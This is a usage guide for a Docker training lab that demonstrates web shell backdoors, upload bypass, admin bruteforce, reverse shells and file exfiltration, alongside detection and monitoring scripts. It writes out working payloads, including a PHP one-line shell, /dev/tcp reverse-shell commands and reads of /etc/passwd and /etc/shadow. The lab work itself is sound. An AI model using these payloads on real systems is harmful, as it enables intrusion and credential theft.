# Backdoor Demo - Usage Examples

This guide provides step-by-step examples of how to use the backdoor demonstration environment.

## Table of Contents
1. [Initial Setup](#initial-setup)
2. [Attack Examples](#attack-examples)
3. [Detection Examples](#detection-examples)
4. [Monitoring Examples](#monitoring-examples)
5. [Troubleshooting](#troubleshooting)

## Initial Setup

### Step 1: Run Setup Script

```bash
cd backdoor-demo
./setup.sh
```

This will:
- Check prerequisites
- Make all scripts executable
- Verify Docker is running
- Check port availability

### Step 2: Start Environment

```bash
make up
```

Or manually:

```bash
docker-compose up -d
```

### Step 3: Verify Running

```bash
make status
```

You should see three containers running:
- `backdoor-victim` (web application)
- `backdoor-attacker` (attack tools)
- `backdoor-monitoring` (monitoring dashboard)

## Attack Examples

### Example 1: Web Shell Exploitation

**Objective:** Execute commands on the victim server via hidden web shell.

**Steps:**

1. Access the attacker console:
   ```bash
   make attack-menu
   ```

2. Select option `1` (Web Shell Exploitation)

3. The script will automatically:
   - Test if backdoor is accessible
   - Run system enumeration commands
   - Provide interactive shell

**Expected Output:**
```
[*] Attack Overview:
    This attack exploits a hidden web shell backdoor (.backdoor.php)
    
[1] Testing backdoor availability...
    ✓ Backdoor is accessible!

[2] Gathering system information...
    → Executing: whoami
    www-data

    → Executing: id
    uid=33(www-data) gid=33(www-data) groups=33(www-data)

[3] Enumerating system...
    → Listing web directory:
    total 48
    drwxr-xr-x 3 www-data www-data 4096 ...
    -rw-r--r-- 1 www-data www-data 2134 ... index.php
    -rw-r--r-- 1 www-data www-data 1842 ... .backdoor.php
    ...
```

**Manual Access:**

You can also access the backdoor directly:
```bash
curl "http://localhost:8080/.backdoor.php?cmd=whoami"
```

Or via browser:
```
http://localhost:8080/.backdoor.php?cmd=ls%20-la
```

### Example 2: File Upload Attack

**Objective:** Upload a malicious PHP file and execute commands.

**Method 1: Via Web Interface**

1. Create a simple web shell:
   ```bash
   echo '<?php system($_GET["c"]); ?>' > /tmp/shell.php
   ```

2. Visit http://localhost:8080

3. Use the file upload form to upload `shell.php`

4. Access the uploaded shell:
   ```
   http://localhost:8080/uploads/shell.php?c=whoami
   ```

**Method 2: Via Attacker Script**

1. Access attacker console:
   ```bash
   make attack-menu
   ```

2. Select option `3` (File Upload Bypass)

3. The script will:
   - Create multiple payload types
   - Try various bypass techniques
   - Test uploaded shells

**Expected Output:**
```
[1] Creating malicious payloads...
    ✓ Created simple.php
    ✓ Created advanced.php
    ✓ Created reverse.php

[2] Uploading payloads...
    [Technique 1] Direct PHP upload
    ✓ Upload successful!
    Access at: http://victim-app:80/uploads/simple.php?cmd=whoami

[3] Testing uploaded shells...
    Testing simple.php...
    ✓ Shell is working!
    Output: www-data
```

### Example 3: Admin Panel Bruteforce

**Objective:** Gain access to admin panel with weak credentials.

**Steps:**

1. Start attack:
   ```bash
   make attack-menu
   ```

2. Select option `4` (Admin Panel Bruteforce)

3. Watch as it tries common credentials

**Expected Output:**
```
[2] Starting bruteforce attack...

[×] Trying: admin:admin
[×] Trying: admin:password
[×] Trying: admin:123456
[✓] SUCCESS! Credentials found:
    Username: admin
    Password: admin123
    Attempts: 4

[3] Testing authenticated access...
    ✓ Successfully accessed admin panel!

[4] Executing commands via admin panel...
    → Executing: whoami
    www-data
```

**Manual Access:**

After finding credentials:
```bash
curl -d "username=admin&password=admin123" \
     -c cookies.txt \
     http://localhost:8080/admin.php
```

### Example 4: Reverse Shell Attack

**Objective:** Establish a reverse shell connection.

**Steps:**

1. In one terminal, start listener:
   ```bash
   docker exec -it backdoor-attacker nc -lvp 4444
   ```

2. In another terminal, trigger reverse shell:
   ```bash
   curl "http://localhost:8080/.backdoor.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/172.20.0.20/4444+0>%261'"
   ```

3. Check first terminal for incoming connection

**Using Attack Script:**

```bash
make attack-menu
# Select option 2 (Reverse Shell Attack)
```

The script will:
- Set up listener
- Trigger multiple reverse shell methods
- Display connection status

### Example 5: Data Exfiltration

**Objective:** Extract sensitive files from the victim.

**Steps:**

1. Access attacker menu:
   ```bash
   make attack-menu
   ```

2. Select option `9` (Data Exfiltration)

3. Script will:
   - Download `/etc/passwd`
   - Download `/etc/shadow` (if accessible)
   - Extract application files
   - Demonstrate various exfiltration methods

**Expected Output:**
```
[1] Exfiltrating system files...
    → Downloading: /etc/passwd
      ✓ Saved (42 lines)
    → Downloading: /etc/shadow
      ✗ Failed or permission denied

[2] Exfiltrating via DNS tunneling (simulation)...
    Original data: SensitiveData123
    Encoded (hex): 53656e7369746976654461746131323

[6] Collecting exfiltrated data summary...
    Exfiltrated Files:
      -rw-r--r-- 1 root root 2.1K ... passwd
      -rw-r--r-- 1 root root 1.5K ... index.php
    
    Total files: 2
    Total size: 3.6K
```

**Manual Exfiltration:**

```bash
# Via web shell
curl "http://localhost:8080/.backdoor.php?download=/etc/passwd"

# Save to file
curl "http://localhost:8080/.backdoor.php?download=/etc/passwd" \
     -o /tmp/exfiltrated_passwd.txt
```

## Detection Examples

### Example 1: Web Shell Detection

**Objective:** Scan for web shells in the application.

**Command:**
```bash
make detect
```

Or run specific detector:
```bash
docker exec backdoor-victim bash /detection/scan_webshell.sh /var/www/html
```

**Expected Output:**
```
[1] Scanning for dangerous PHP functions...
    → Searching for: system
      ⚠ FOUND:
        /var/www/html/.backdoor.php:15:system($cmd);
        /var/www/html/admin.php:72:system($command);

[2] Scanning for suspicious patterns...
    → Searching for: $_GET\[.*cmd
      ⚠ FOUND:
        /var/www/html/.backdoor.php:12:if(isset($_GET['cmd']))

[3] Scanning for hidden files...
    Found hidden files:
      • /var/www/html/.backdoor.php
        ⚠ This is a PHP file!

[!] WARNING: Found 3 potential web shells!
```

### Example 2: Network Analysis

**Objective:** Detect suspicious network connections.

**Command:**
```bash
docker exec backdoor-victim bash /detection/network_analysis.sh
```

**What to Look For:**

1. **Outbound connections to unusual ports:**
   ```
   ⚠ SUSPICIOUS PORT DETECTED!
   tcp  0  1  172.20.0.10:45678  172.20.0.20:4444  ESTABLISHED
   ```

2. **Shell processes with network connections:**
   ```
   ⚠ SUSPICIOUS: Shell process with network connection!
   PID: 1234
   Process: bash -i
   Connections: 172.20.0.10:45678 -> 172.20.0.20:4444
   ```

3. **Reverse shell patterns:**
   ```
   ⚠ REVERSE SHELL DETECTED!
   www-data  1234  bash -i >& /dev/tcp/172.20.0.20/4444 0>&1
   ```

### Example 3: File Integrity Check

**Command:**
```bash
docker exec backdoor-victim bash /detection/integrity_check.sh
```

**First Run:**
```
[2] Checking file checksums...
    Creating baseline checksums...
    ✓ Baseline created at /tmp/baseline_checksums.txt
    Run this script again to check for changes
```

**After Modifications:**
```
[2] Checking file checksums...
    Comparing against baseline...
      ⚠ MODIFIED: /var/www/html/index.php
        Baseline: d41d8cd98f00b204e9800998ecf8427e
        Current:  7d793037a0760186574b0282f2f435e7
```

### Example 4: Persistence Detection

**Command:**
```bash
docker exec backdoor-victim bash /detection/persistence_scan.sh
```

**Expected Findings:**

```
[1] Checking cron jobs...
    User: www-data
      */5 * * * * /tmp/.hidden_backdoor
      ⚠ SUSPICIOUS CRON JOB!

[4] Checking SSH authorized_keys...
    User: root
    Keys:
      ssh-rsa AAAA...backdoor@attacker
      ⚠ SUSPICIOUS SSH KEY!

[7] Checking kernel modules...
    Loaded kernel modules:
      rootkit_module
      ⚠ SUSPICIOUS MODULE NAME!
```

## Monitoring Examples

### Example 1: Real-Time Dashboard

**Access:**
```
http://localhost:9090
```

**What You'll See:**

1. **System Statistics:**
   - Network connections count
   - HTTP requests
   - Suspicious activities
   - Total alerts

2. **Recent Alerts:**
   - Web shell access attempts
   - Unusual outbound connections
   - File modifications

3. **Network Activity:**
   - Source and destination IPs
   - Ports used
   - Connection timestamps

4. **HTTP Requests:**
   - Request method and URL
   - Source IP
   - Timestamp

### Example 2: Log Analysis

**Analyze Apache Logs:**

```bash
docker exec backdoor-monitoring python3 /monitoring/scripts/log_analyzer.py /logs/access.log
```

**Output:**
```
Total lines analyzed: 1542
Suspicious requests: 23
Unique IP addresses: 5

Attack Types Detected:
  • webshell: 12 attempts
  • directory_traversal: 5 attempts
  • rce: 4 attempts
  • lfi: 2 attempts

Top Suspicious IP Addresses:
  • 172.20.0.20: 18 suspicious requests
  • 172.20.0.30: 5 suspicious requests
```

### Example 3: Packet Capture

**Capture and Analyze Traffic:**

```bash
docker exec -it backdoor-monitoring python3 /monitoring/scripts/packet_capture.py eth0
```

**Detected Patterns:**
```
[!] ALERT: SUSPICIOUS_PAYLOAD
    Time: 2025-01-15 10:23:45
    Source: 172.20.0.20:45678
    Destination: 172.20.0.10:80
    Pattern: cmd=
    Preview: GET /.backdoor.php?cmd=whoami HTTP/1.1...
```

## Troubleshooting

### Issue: Containers Won't Start

**Solution:**
```bash
# Check Docker logs
make logs

# Check specific container
docker logs backdoor-victim

# Rebuild
make down
make build
make up
```

### Issue: Can't Access Web Interface

**Check:**
1. Is the container running?
   ```bash
   docker ps | grep backdoor
   ```

2. Is the port accessible?
   ```bash
   curl http://localhost:8080
   ```

3. Check firewall:
   ```bash
   # macOS
   pfctl -s all
   
   # Linux
   iptables -L
   ```

### Issue: Attack Scripts Not Working

**Solution:**
```bash
# Make scripts executable
chmod +x detection/*.sh
chmod +x attacker-tools/exploits/*.sh

# Or run setup again
./setup.sh
```

### Issue: Network Connectivity Problems

**Check Docker Network:**
```bash
docker network inspect backdoor-demo_backdoor-net
```

**Test Connectivity:**
```bash
# From attacker to victim
docker exec backdoor-attacker ping -c 3 victim-app

# Check DNS resolution
docker exec backdoor-attacker nslookup victim-app
```

### Issue: Port Already in Use

**Find Process:**
```bash
# macOS
lsof -i :8080

# Linux
netstat -tulpn | grep 8080
```

**Change Port:**

Edit `docker-compose.yml`:
```yaml
services:
  victim-app:
    ports:
      - "8081:80"  # Changed from 8080
```

## Advanced Usage

### Custom Attack Scripts

Create your own attack script:

```bash
cat > custom_attack.sh << 'EOF'
#!/bin/bash
TARGET=${1:-victim-app}
curl "http://$TARGET/.backdoor.php?cmd=whoami"
EOF

chmod +x custom_attack.sh

# Copy to attacker container
docker cp custom_attack.sh backdoor-attacker:/attacks/
docker exec backdoor-attacker /attacks/custom_attack.sh
```

### Persistent Shell

Establish a persistent shell session:

```bash
# On attacker
docker exec -it backdoor-attacker /bin/bash

# Inside container
cd /attacks
nc -lvp 4444 &

# Trigger reverse shell
curl "http://victim-app/.backdoor.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/attacker-tools/4444+0>%261'"
```

### Log Everything

Enable comprehensive logging:

```bash
# Start with logging
docker-compose up 2>&1 | tee demo.log

# Or log specific container
docker logs -f backdoor-victim > victim.log 2>&1 &
```

## Best Practices

1. **Always run in isolated environment**
2. **Document what you learn**
3. **Practice detection alongside attacks**
4. **Clean up when done:** `make clean`
5. **Never use against unauthorized systems**

## Learning Path

### Beginner
1. Run web shell attack
2. Try file upload
3. Use monitoring dashboard
4. Run detection scripts

### Intermediate
1. Establish reverse shell
2. Try persistence mechanisms
3. Practice data exfiltration
4. Analyze logs manually

### Advanced
1. Chain multiple techniques
2. Create custom payloads
3. Bypass detection methods
4. Develop custom detectors

---

**Remember:** This is for educational purposes only. Always practice ethical hacking!

